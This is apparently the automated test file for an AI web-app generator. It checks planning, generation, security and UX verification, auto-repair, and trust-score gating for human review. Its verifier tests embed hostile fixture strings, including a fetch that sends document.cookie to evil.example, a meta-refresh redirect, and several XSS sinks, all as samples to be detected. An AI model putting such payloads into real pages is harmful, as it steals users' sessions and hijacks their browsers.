'use strict';

const assert = require('assert');
const fs = require('fs');
const path = require('path');

const KG = require('../js/knowledge-graph');
const Planner = require('../js/planner');
const Generator = require('../js/generator');
const Verifier = require('../js/verifier');
const Pipeline = require('../js/pipeline');
const Highlighter = require('../js/highlighter');

const results = [];
let passed = 0;
let failed = 0;

function test(name, fn) {
  try {
    fn();
    passed++;
    results.push({ name, status: 'PASS' });
    console.log('  [PASS] ' + name);
  } catch (err) {
    failed++;
    results.push({ name, status: 'FAIL', error: err.message });
    console.error('  [FAIL] ' + name + ' -> ' + err.message);
  }
}

console.log('=== AgentForge Automated Test Suite ===\n');
console.log('Knowledge Graph size: ' + KG.NODES.length + ' nodes, ' + KG.EDGES.length + ' edges\n');

// 1. Prompt Parsing Tests
test('Planner parses bakery prompt (type, palette, features, brand)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  assert.strictEqual(p.appType, 'bakery');
  assert.strictEqual(p.palette.key, 'amber');
  assert.strictEqual(p.brandName, 'Golden Crust Bakery');
  assert.ok(p.features.includes('menu'));
  assert.ok(p.features.includes('cart'));
  assert.ok(p.features.includes('orderForm'));
});

test('Planner parses clinic prompt (type, palette, features)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[1].prompt);
  assert.strictEqual(p.appType, 'clinic');
  assert.strictEqual(p.palette.key, 'teal');
  assert.ok(p.features.includes('booking'));
});

test('Planner parses portfolio prompt (type, palette, features)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[2].prompt);
  assert.strictEqual(p.appType, 'portfolio');
  assert.strictEqual(p.palette.key, 'indigo');
  assert.ok(p.features.includes('portfolioGrid'));
  assert.ok(p.features.includes('contactForm'));
});

test('Planner parses expense tracker prompt (type, palette, features)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[3].prompt);
  assert.strictEqual(p.appType, 'expense');
  assert.strictEqual(p.palette.key, 'emerald');
  assert.ok(p.features.includes('expenseLog'));
  assert.ok(p.features.includes('budgetChart'));
  assert.ok(p.features.includes('csvExport'));
});

test('Planner parses arbitrary custom prompt with color & feature keywords', () => {
  const p = Planner.plan('Build a rose pink yoga studio called "Lotus Flow" with class booking, search filter, and contact form.');
  assert.strictEqual(p.appType, 'fitness');
  assert.strictEqual(p.palette.key, 'rose');
  assert.strictEqual(p.brandName, 'Lotus Flow');
  assert.ok(p.features.includes('booking'));
  assert.ok(p.features.includes('contactForm'));
});

test('Planner handles vague/empty prompt gracefully without throwing', () => {
  const p = Planner.plan('make me a cool website');
  assert.ok(p.appType);
  assert.ok(p.palette && p.palette.bg);
  assert.ok(p.features.length >= 2);
});

// Brand-name and keyword regressions
for (const [prompt, brand] of [
  ["Build a bakery website for Priya's Cakes with menu", "Priya's Cakes"],
  ['bakery website for my shop called sweet crumbs', 'Sweet Crumbs'],
  ['A website for a bakery named Anbu Bakery with order form', 'Anbu Bakery'],
  ['Create a clinic booking app for Dr. Kumar', 'Dr. Kumar'],
  ['Make an expense tracker for College Students', 'LedgerFlow'],
  ['Bakery called \u201CCrumb & Co\u201D with cart', 'Crumb & Co']
]) {
  test('Brand name: ' + prompt, () => assert.strictEqual(Planner.plan(prompt).brandName, brand));
}

test('Keywords match whole words only ("steam" is not "tea")', () => {
  assert.notStrictEqual(Planner.plan('a steam engine history page').appType, 'cafe');
  assert.strictEqual(Planner.plan('online book store').appType, 'library');
});

test("Generated app stays valid when the name has an apostrophe", () => {
  for (const kind of ['bakery website', 'clinic booking app', 'developer portfolio', 'expense tracker', 'todo planner']) {
    const run = Pipeline.runPipeline(kind + " called Priya's Own");
    assert.deepStrictEqual(run.verification.syntax.issues, []);
  }
});

// 2. Knowledge Graph / GraphRAG Tests
test('KnowledgeGraph retrieves domain node, components, edges, and all 3 guardrails', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const ret = KG.retrieve(p);
  assert.ok(ret.retrievedIds.includes('dom-bakery'), 'Missing dom-bakery');
  assert.ok(ret.retrievedIds.includes('cmp-cart'), 'Missing cmp-cart');
  assert.ok(ret.retrievedIds.includes('grd-xss'), 'Missing grd-xss');
  assert.ok(ret.retrievedIds.includes('grd-a11y'), 'Missing grd-a11y');
  assert.ok(ret.retrievedIds.includes('grd-offline'), 'Missing grd-offline');
  assert.ok(ret.activeEdges.length >= 8, 'Expected >= 8 active edges');
  assert.ok(ret.groundingScore >= 85, 'Expected groundingScore >= 85, got ' + ret.groundingScore);
});

test('KnowledgeGraph edges reference valid node IDs only', () => {
  const ids = new Set(KG.NODES.map((n) => n.id));
  for (const e of KG.EDGES) {
    assert.ok(ids.has(e.from), 'Broken edge from: ' + e.from);
    assert.ok(ids.has(e.to), 'Broken edge to: ' + e.to);
  }
});

// 3. Generation tests for 4 flagship examples
for (const ex of Pipeline.EXAMPLE_PROMPTS) {
  test('Generator creates valid offline interactive app for ' + ex.id, () => {
    const p = Planner.plan(ex.prompt);
    const r = KG.retrieve(p);
    const gen = Generator.generate(p, r);
    assert.ok(gen.html.includes('<!DOCTYPE html>'));
    assert.ok(gen.html.includes('<meta name="viewport"'));
    assert.ok(!/<script\b[^>]*\bsrc\s*=\s*["']https?:/i.test(gen.html), 'Must not include external scripts');
    assert.ok(!/https?:\/\//i.test(gen.html.replace(/<!--[\s\S]*?-->/g, '')), 'Should have zero external URLs for offline use');
    // Confirm inline script parses cleanly
    const match = gen.html.match(/<script>([\s\S]*?)<\/script>/i);
    assert.ok(match && match[1].trim().length > 200, 'Expected substantial inline JS');
    new Function(match[1]); // throws SyntaxError if invalid JS
    const v = Verifier.runAllPasses(gen.html, r.groundingScore);
    assert.strictEqual(v.syntax.ok, true, 'Syntax failed: ' + JSON.stringify(v.syntax.issues));
    assert.strictEqual(v.security.ok, true, 'Security failed: ' + JSON.stringify(v.security.issues));
    assert.strictEqual(v.ux.ok, true, 'UX failed: ' + JSON.stringify(v.ux.issues));
    assert.ok(v.trust.score >= 85, 'Trust score below 85: ' + v.trust.score);
  });
}

// 4. Verification engine catches seeded defects
test('Verifier catches seeded inline XSS handler (SEC-01)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const bad = Generator.generate(p, KG.retrieve(p), { injectDefect: 'xss_handler' }).html;
  const sec = Verifier.verifySecurity(bad);
  assert.strictEqual(sec.ok, false);
  assert.ok(sec.issues.some((i) => i.id === 'SEC-01'), 'Expected SEC-01');
});

test('Verifier catches seeded external script src (SEC-02)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const bad = Generator.generate(p, KG.retrieve(p), { injectDefect: 'external_script' }).html;
  const sec = Verifier.verifySecurity(bad);
  assert.strictEqual(sec.ok, false);
  assert.ok(sec.issues.some((i) => i.id === 'SEC-02'), 'Expected SEC-02');
});

test('Verifier catches document.write, eval, javascript: URI, and unescaped innerHTML', () => {
  const sample = '<!DOCTYPE html><html lang="en"><head><title>X</title></head><body><main><a href="javascript:alert(1)">Bad</a></main><script>document.write(x); eval(y); el.innerHTML = userInput;</script></body></html>';
  const sec = Verifier.verifySecurity(sample);
  assert.ok(sec.issues.some((i) => i.id === 'SEC-04'), 'Expected SEC-04');
  assert.ok(sec.issues.some((i) => i.id === 'SEC-05'), 'Expected SEC-05');
  assert.ok(sec.issues.some((i) => i.id === 'SEC-06'), 'Expected SEC-06');
  assert.ok(sec.issues.some((i) => i.id === 'SEC-08'), 'Expected SEC-08');
});

test('Verifier catches seeded missing form label (UX-03)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const bad = Generator.generate(p, KG.retrieve(p), { injectDefect: 'missing_label' }).html;
  const ux = Verifier.verifyUX(bad);
  assert.ok(ux.issues.some((i) => i.id === 'UX-03'), 'Expected UX-03');
});

test('Verifier catches seeded unbalanced HTML tag (SYN-04)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const bad = Generator.generate(p, KG.retrieve(p), { injectDefect: 'unbalanced_tag' }).html;
  const syn = Verifier.verifySyntax(bad);
  assert.strictEqual(syn.ok, false);
  assert.ok(syn.issues.some((i) => i.id === 'SYN-04'), 'Expected SYN-04');
});

test('Verifier catches seeded low WCAG contrast (UX-05)', () => {
  const p = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
  const bad = Generator.generate(p, KG.retrieve(p), { injectDefect: 'low_contrast' }).html;
  const ux = Verifier.verifyUX(bad);
  assert.ok(ux.issues.some((i) => i.id === 'UX-05'), 'Expected UX-05');
  assert.ok(ux.contrastRatio < 4.5, 'Expected contrast < 4.5');
});

test('Verifier catches broken inline JS syntax (SYN-06)', () => {
  const bad = '<!DOCTYPE html><html lang="en"><head><title>Bad</title></head><body><main><h1>Hi</h1></main><script>function oops( { return 1;</script></body></html>';
  const syn = Verifier.verifySyntax(bad);
  assert.strictEqual(syn.ok, false);
  assert.ok(syn.issues.some((i) => i.id === 'SYN-06'), 'Expected SYN-06');
});

// 5. Auto-Repair bounded retry tests
test('Pipeline auto-repairs multi-defect (XSS + missing label + external script) within max 3 retries', () => {
  const run = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[0].prompt, { injectDefect: 'multi' });
  assert.ok(run.issuesFoundInitial >= 3, 'Expected >= 3 initial issues, got ' + run.issuesFoundInitial);
  assert.ok(run.retries >= 1 && run.retries <= 3, 'Retries out of bounds: ' + run.retries);
  assert.strictEqual(run.verification.security.ok, true, 'Security should pass after repair');
  assert.strictEqual(run.verification.ux.ok, true, 'UX should pass after repair');
  assert.strictEqual(run.verification.trust.decision, 'AUTO_SHIP', 'Expected AUTO_SHIP after repair');
  assert.ok(run.verification.trust.score >= 85, 'Expected trust >= 85 after repair, got ' + run.verification.trust.score);
  assert.ok(run.trace.some((e) => e.agent === 'Auto-Repair Loop'), 'Trace should record Auto-Repair Loop');
});

test('Pipeline auto-repairs unbalanced HTML tag & low contrast cleanly', () => {
  const r1 = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[1].prompt, { injectDefect: 'unbalanced_tag' });
  assert.strictEqual(r1.verification.syntax.ok, true);
  assert.strictEqual(r1.shipStatus, 'SHIPPED');
  const r2 = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[2].prompt, { injectDefect: 'low_contrast' });
  assert.strictEqual(r2.verification.ux.ok, true);
  assert.strictEqual(r2.shipStatus, 'SHIPPED');
});

// 6. Trust score calculation & Human Review Queue trigger
test('Trust score threshold gates exact 84 -> HUMAN_REVIEW and 85 -> AUTO_SHIP', () => {
  const t84 = Verifier.computeTrust({ score: 84, issues: [] }, { score: 84, issues: [] }, { score: 84, issues: [] }, 84);
  assert.strictEqual(t84.score, 84);
  assert.strictEqual(t84.confidence, 0.84);
  assert.strictEqual(t84.decision, 'HUMAN_REVIEW');

  const t85 = Verifier.computeTrust({ score: 85, issues: [] }, { score: 85, issues: [] }, { score: 85, issues: [] }, 85);
  assert.strictEqual(t85.score, 85);
  assert.strictEqual(t85.confidence, 0.85);
  assert.strictEqual(t85.decision, 'AUTO_SHIP');
});

test('Unresolved critical security issue caps trust <= 62 and blocks shipping', () => {
  const t = Verifier.computeTrust(
    { score: 100, issues: [] },
    { score: 60, issues: [{ id: 'SEC-01', severity: 'critical', message: 'XSS' }] },
    { score: 100, issues: [] },
    100
  );
  assert.ok(t.score <= 62, 'Expected capped score <= 62, got ' + t.score);
  assert.strictEqual(t.policyBlocked, true);
  assert.strictEqual(t.decision, 'HUMAN_REVIEW');
});

test('Held build cannot be exported; approval needs a reason', () => {
  const run = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[0].prompt, { forceLowConfidence: true });
  assert.strictEqual(Pipeline.canExport(run), false);
  assert.strictEqual(Pipeline.approveRun(run, '   '), false);
  assert.strictEqual(Pipeline.approveRun(run, 'Checked the order form by hand'), true);
  assert.strictEqual(Pipeline.canExport(run), true);
});

test('Critical issues block approval and export', () => {
  const run = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[0].prompt, { forceLowConfidence: true });
  run.verification.trust.unresolvedCriticals = 1;
  assert.strictEqual(Pipeline.approveRun(run, 'Trying to override the block'), false);
  assert.strictEqual(Pipeline.canExport(run), false);
});

const unsafePage = (body) => '<!DOCTYPE html><html lang="en"><head><title>t</title><meta name="viewport" content="width=device-width">' +
  '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'"><style>:root{--bg:#fff;--text:#000}@media (max-width:1px){}</style></head><body><main><h1>x</h1>' + body + '</main></body></html>';

for (const [name, body] of [
  ['outerHTML', '<script>document.body.outerHTML = location.hash</script>'],
  ['insertAdjacentHTML', '<script>document.body.insertAdjacentHTML("beforeend", location.hash)</script>'],
  ['raw innerHTML beside textContent', '<script>document.body.textContent="";document.body.innerHTML = location.hash</script>'],
  ['fetch exfiltration', '<script>fetch("https://evil.example/?" + document.cookie)</script>'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example">'],
  ['string setTimeout', '<script>setTimeout("alert(1)", 1)</script>'],
  ['slash handler', '<img src="x" alt="x"/onerror="alert(1)">'],
  ['remote image', '<img alt="x" src="https://evil.example/p.png">'],
  ['unnamed button', '<button></button>']
]) {
  test('Held for review: ' + name, () => {
    assert.strictEqual(Verifier.runAllPasses(unsafePage(body), 100).trust.decision, 'HUMAN_REVIEW');
  });
}

test('The clean test page itself passes (no false alarm)', () => {
  assert.strictEqual(Verifier.runAllPasses(unsafePage('<p>ok</p>'), 100).trust.decision, 'AUTO_SHIP');
});

test('Evidence lists every rule and marks the failing one with its proof', () => {
  const res = Verifier.runAllPasses(unsafePage('<script>fetch("/x")</script>'), 100);
  const failed = Verifier.evidence(res.issues).filter((r) => !r.passed);
  assert.deepStrictEqual(failed.map((r) => r.id), ['SEC-12']);
  assert.ok(failed[0].detail.includes('fetch('));
});

test('Force low-confidence flag triggers Human Review Queue (< 85)', () => {
  const run = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[1].prompt, { forceLowConfidence: true });
  assert.ok(run.verification.trust.score < 85, 'Expected trust < 85');
  assert.strictEqual(run.verification.trust.decision, 'HUMAN_REVIEW');
  assert.strictEqual(run.shipStatus, 'AWAITING_HUMAN_REVIEW');
});

test('Unrepairable syntax error stops at retry cap and triggers HUMAN_REVIEW', () => {
  const broken = '<!DOCTYPE html><html lang="en"><head><title>B</title></head><body><main><h1>B</h1></main><script>const x = (;</script></body></html>';
  const v = Verifier.runAllPasses(broken, 90);
  assert.strictEqual(v.syntax.ok, false);
  assert.strictEqual(v.trust.policyBlocked, true);
  assert.strictEqual(v.trust.decision, 'HUMAN_REVIEW');
});

// 7. Highlighter safety
test('Syntax highlighter escapes raw HTML tags safely', () => {
  const h = Highlighter.highlight('<script>alert("x")</script>');
  assert.ok(!h.includes('<script>'), 'Raw script tag must be escaped');
  assert.ok(h.includes('&lt;script') && h.includes('&gt;'), 'Expected HTML-escaped script tag tokens');
});

// 8. Full 12-Prompt Evaluation Suite
let evalSuite = null;
test('All 12 evaluation prompts PASS with trust >= 85 and zero failures', () => {
  evalSuite = Pipeline.runEvaluationSuite();
  assert.strictEqual(evalSuite.total, 12);
  assert.strictEqual(evalSuite.passed, 12, 'Failures: ' + JSON.stringify(evalSuite.results.filter((r) => r.status !== 'PASS')));
  assert.strictEqual(evalSuite.passRate, 100);
  assert.ok(evalSuite.avgTrust >= 95, 'Expected avg trust >= 95, got ' + evalSuite.avgTrust);
});

// 9. Verify zero syntax errors in browser UI scripts
for (const file of ['app.js', 'graph-viz.js', 'highlighter.js', 'knowledge-graph.js', 'planner.js', 'generator.js', 'verifier.js', 'pipeline.js']) {
  test('Syntax check passes for js/' + file, () => {
    const src = fs.readFileSync(path.join(__dirname, '..', 'js', file), 'utf8');
    new Function(src);
  });
}

// Save real measured test & eval results for PPTX, PDF, README, Video
const summary = {
  timestamp: new Date().toISOString(),
  knowledgeGraph: { nodes: KG.NODES.length, edges: KG.EDGES.length },
  unitTests: { total: passed + failed, passed, failed, passRate: Number(((passed / (passed + failed)) * 100).toFixed(1)) },
  evaluation: evalSuite,
  selfTest: (() => {
    const sp = Planner.plan(Pipeline.EXAMPLE_PROMPTS[0].prompt);
    const seededHtml = Generator.generate(sp, KG.retrieve(sp), { injectDefect: 'multi' }).html;
    const before = Verifier.runAllPasses(seededHtml, 96);
    const repaired = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[0].prompt, { injectDefect: 'multi' });
    const gated = Pipeline.runPipeline(Pipeline.EXAMPLE_PROMPTS[1].prompt, { forceLowConfidence: true });
    return {
      seededIssuesDetected: before.issues.length,
      trustBeforeRepair: before.trust.score,
      retriesUsed: repaired.retries,
      fixesApplied: repaired.issuesFixedTotal,
      trustAfterRepair: repaired.verification.trust.score,
      gatedTrustScore: gated.verification.trust.score,
      gatedDecision: gated.verification.trust.decision
    };
  })(),
  cases: results
};

fs.writeFileSync(path.join(__dirname, 'eval-results.json'), JSON.stringify(summary, null, 2));

console.log('\n=== Summary ===');
console.log('Unit Tests: ' + passed + '/' + (passed + failed) + ' passed (' + summary.unitTests.passRate + '%)');
if (evalSuite) {
  console.log('12-Prompt Eval: ' + evalSuite.passed + '/' + evalSuite.total + ' passed | Avg Trust: ' + evalSuite.avgTrust + '/100 | Avg Time: ' + evalSuite.avgTimeMs + ' ms');
}
console.log('Seeded Multi-Defect Repair: before=' + summary.selfTest.trustBeforeRepair + ' -> after=' + summary.selfTest.trustAfterRepair + ' in ' + summary.selfTest.retriesUsed + ' retry(s), ' + summary.selfTest.fixesApplied + ' fixes');
console.log('Saved results to tests/eval-results.json');

process.exit(failed > 0 ? 1 : 0);
